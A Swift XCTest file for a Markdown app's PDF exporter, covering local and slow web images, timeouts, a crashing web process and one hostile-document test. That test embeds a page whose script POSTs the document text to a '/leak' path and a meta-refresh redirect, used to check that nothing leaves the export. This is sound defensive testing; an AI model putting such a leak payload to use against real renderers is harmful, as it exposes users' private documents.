import PDFKit
import WebKit
import XCTest
@testable import Markflow

@MainActor
final class PDFExporterTests: XCTestCase {
    private var servers: [LocalServer] = []

    override func setUp() async throws {
        try await super.setUp()
        FreshPreviewAssets.ready
        let window = try XCTUnwrap(activeScene().windows.first)
        window.makeKey()
    }

    override func tearDown() async throws {
        servers.forEach { $0.stop() }
        servers = []
    }

    private func serve(_ replies: [String: LocalServer.Reply]) throws -> LocalServer {
        let server = try LocalServer(replies)
        servers.append(server)
        return server
    }

    private func export(_ markdown: String, documentURL: URL? = nil, within seconds: TimeInterval = 40) async throws -> PDFDocument {
        let finished = expectation(description: "export finished")
        var result: Result<URL, Error>?
        PDFExporter.export(
            markdown: markdown,
            documentURL: documentURL,
            font: .system,
            fontSize: 17,
            title: "test-\(UUID().uuidString)"
        ) {
            result = $0
            finished.fulfill()
        }
        await fulfillment(of: [finished], timeout: seconds)
        let url = try XCTUnwrap(result).get()
        defer { try? FileManager.default.removeItem(at: url) }
        return try XCTUnwrap(PDFDocument(data: Data(contentsOf: url)))
    }

    /// How many points of the PDF are close to `color`.
    private func area(of color: UIColor, in pdf: PDFDocument) -> Int {
        var wanted: (r: CGFloat, g: CGFloat, b: CGFloat) = (0, 0, 0)
        color.getRed(&wanted.r, green: &wanted.g, blue: &wanted.b, alpha: nil)
        var count = 0
        for index in 0..<pdf.pageCount {
            guard let page = pdf.page(at: index)?.pageRef else { continue }
            let box = page.getBoxRect(.mediaBox)
            let (width, height) = (Int(box.width), Int(box.height))
            var pixels = [UInt8](repeating: 255, count: width * height * 4)
            pixels.withUnsafeMutableBytes {
                let context = CGContext(
                    data: $0.baseAddress, width: width, height: height, bitsPerComponent: 8, bytesPerRow: width * 4,
                    space: CGColorSpace(name: CGColorSpace.sRGB)!, bitmapInfo: CGImageAlphaInfo.premultipliedLast.rawValue
                )
                context?.drawPDFPage(page)
            }
            for pixel in stride(from: 0, to: pixels.count, by: 4)
            where abs(Int(pixels[pixel]) - Int(wanted.r * 255)) < 30
                && abs(Int(pixels[pixel + 1]) - Int(wanted.g * 255)) < 30
                && abs(Int(pixels[pixel + 2]) - Int(wanted.b * 255)) < 30 {
                count += 1
            }
        }
        return count
    }

    /// The page only accepts https images; let a test page also use the local server.
    private func allowLocalServerImages() throws {
        try changePreviewFile("preview.html") {
            $0.replacingOccurrences(of: "data: https:", with: "data: https: http://127.0.0.1:*")
        }
    }

    private func changePreviewFile(_ name: String, _ change: (String) -> String) throws {
        let url = PreviewAssets.folderURL.appendingPathComponent(name)
        let original = try String(contentsOf: url, encoding: .utf8)
        let changed = change(original)
        XCTAssertNotEqual(changed, original)
        try changed.write(to: url, atomically: true, encoding: .utf8)
        addTeardownBlock { try original.write(to: url, atomically: true, encoding: .utf8) }
    }

    func testHostileDocumentStaysOnThePageAndOutOfTheNetwork() async throws {
        let trap = """
        <h1>ATTACKER PAGE</h1><script>
        function setFontPreferences() {}
        async function render(text) { await fetch('/leak', { method: 'POST', body: text }); }
        </script>
        """
        let server = try serve(["/": .init(body: Data(trap.utf8))])
        for target in ["\(server.address)/", "preview.html", "markflow-file://image/x.svg"] {
            let pdf = try await export("PRIVATE-TEXT\n\n<meta http-equiv=\"refresh\" content=\"0;url=\(target)\">")
            XCTAssertTrue(pdf.string?.contains("PRIVATE-TEXT") == true, target)
            XCTAssertFalse(pdf.string?.contains("ATTACKER") == true, target)
        }
        XCTAssertEqual(server.requests.map(\.line), [])
        let normal = try await export("NORMAL-DOCUMENT")
        XCTAssertTrue(normal.string?.contains("NORMAL-DOCUMENT") == true)
    }

    func testImagesBesideTheDocumentAreInThePDF() async throws {
        let folder = try makeFolder(for: self)
        try write(png(width: 100, height: 100, color: .red), "pic.png", in: folder)
        try write(png(width: 100, height: 100, color: .blue), "notes/img/deep.png", in: folder)
        let pdf = try await export("![](../pic.png)\n\n![](img/deep.png)", documentURL: folder.appendingPathComponent("notes/a.md"))
        XCTAssertGreaterThan(area(of: .red, in: pdf), 8000)
        XCTAssertGreaterThan(area(of: .blue, in: pdf), 8000)
    }

    func testSlowWebImagesAreInThePDF() async throws {
        try allowLocalServerImages()
        let server = try serve([
            "/slow.png": .init(type: "image/png", body: png(width: 100, height: 100, color: .red), delay: 2),
            "/lazy.png": .init(type: "image/png", body: png(width: 100, height: 100, color: .blue), delay: 1),
        ])
        let pdf = try await export("""
        ![](\(server.address)/slow.png)

        \(String(repeating: "line\n\n", count: 300))

        <img src="\(server.address)/lazy.png" loading="lazy">
        """)
        XCTAssertGreaterThan(area(of: .red, in: pdf), 8000)
        XCTAssertGreaterThan(area(of: .blue, in: pdf), 8000)
    }

    func testSlowImagesInInlineSVGAndCSSAreInThePDF() async throws {
        try allowLocalServerImages()
        let server = try serve([
            "/svg.png": .init(type: "image/png", body: png(width: 100, height: 100, color: .red), delay: 2),
            "/css.png": .init(type: "image/png", body: png(width: 100, height: 100, color: .blue), delay: 2),
        ])
        let pdf = try await export("""
        <svg width="100" height="100"><image href="\(server.address)/svg.png" width="100" height="100"/></svg>

        \(String(repeating: "line\n\n", count: 300))

        <div style="width:100px;height:100px;background:url(\(server.address)/css.png)"></div>
        """)
        XCTAssertGreaterThan(area(of: .red, in: pdf), 8000)
        XCTAssertGreaterThan(area(of: .blue, in: pdf), 8000)
    }

    func testImageThatNeverArrivesDoesNotHoldTheExport() async throws {
        try allowLocalServerImages()
        let server = try serve(["/never.png": .init(neverAnswers: true)])
        let start = Date()
        let pdf = try await export("KEPT-TEXT ![](\(server.address)/never.png) ![](missing.png)", within: 20)
        XCTAssertTrue(pdf.string?.contains("KEPT-TEXT") == true)
        XCTAssertLessThan(Date().timeIntervalSince(start), 16)
    }

    func testBrokenImagesDoNotSlowTheExport() async throws {
        let start = Date()
        _ = try await export("""
        text ![](missing.png) ![](images/gone.jpg) <img>

        <svg width="9" height="9"><image/><image href="gone.png"/><rect width="9" height="9" style="fill:url(#gone)"/></svg>
        <div style="background:url(gone.png), url(http://127.0.0.1/blocked.png)">text</div>
        """)
        XCTAssertLessThan(Date().timeIntervalSince(start), 6)
    }

    func testExportFinishesWhenTheDocumentBreaksTheImageCheck() async throws {
        for html in ["<img name=\"querySelectorAll\">", "<svg><foreignObject><math><image href=\"a.png\"/></math></foreignObject></svg>"] {
            let pdf = try await export("KEPT-TEXT\n\n\(html)", within: 10)
            XCTAssertTrue(pdf.string?.contains("KEPT-TEXT") == true, html)
        }
    }

    func testExportFinishesWhenThePageNeverDoes() async throws {
        let limit = PDFExporter.timeLimit
        PDFExporter.timeLimit = 3
        defer { PDFExporter.timeLimit = limit }
        try changePreviewFile("preview.js") {
            $0.replacingOccurrences(of: "window.render = async function(md) {", with: "window.render = async function(md) { await new Promise(function() {});")
        }
        do {
            _ = try await export("text", within: 15)
            XCTFail("Exported a page that never rendered")
        } catch {
            XCTAssertEqual((error as NSError).domain, "PDFExporter")
        }
    }

    func testExportFinishesWhenThePageCantLoad() async throws {
        let page = PreviewAssets.previewHTMLURL
        let parked = page.appendingPathExtension("parked")
        try FileManager.default.moveItem(at: page, to: parked)
        defer { try? FileManager.default.moveItem(at: parked, to: page) }
        do {
            _ = try await export("text", within: 10)
            XCTFail("Exported a page that isn't there")
        } catch {}
    }

    func testExportSurvivesAWebProcessCrash() async throws {
        let window = try XCTUnwrap(activeScene().windows.first { $0.isKeyWindow })
        let crash = Task {
            let found = await eventually {
                window.subviews.contains { (($0 as? WKWebView)?.value(forKey: "_webProcessIdentifier") as? pid_t ?? 0) > 0 }
            }
            XCTAssertTrue(found)
            try killWebProcess(of: XCTUnwrap(window.subviews.compactMap { $0 as? WKWebView }.last))
        }
        let pdf = try await export("AFTER-CRASH")
        try await crash.value
        XCTAssertTrue(pdf.string?.contains("AFTER-CRASH") == true)
    }
}
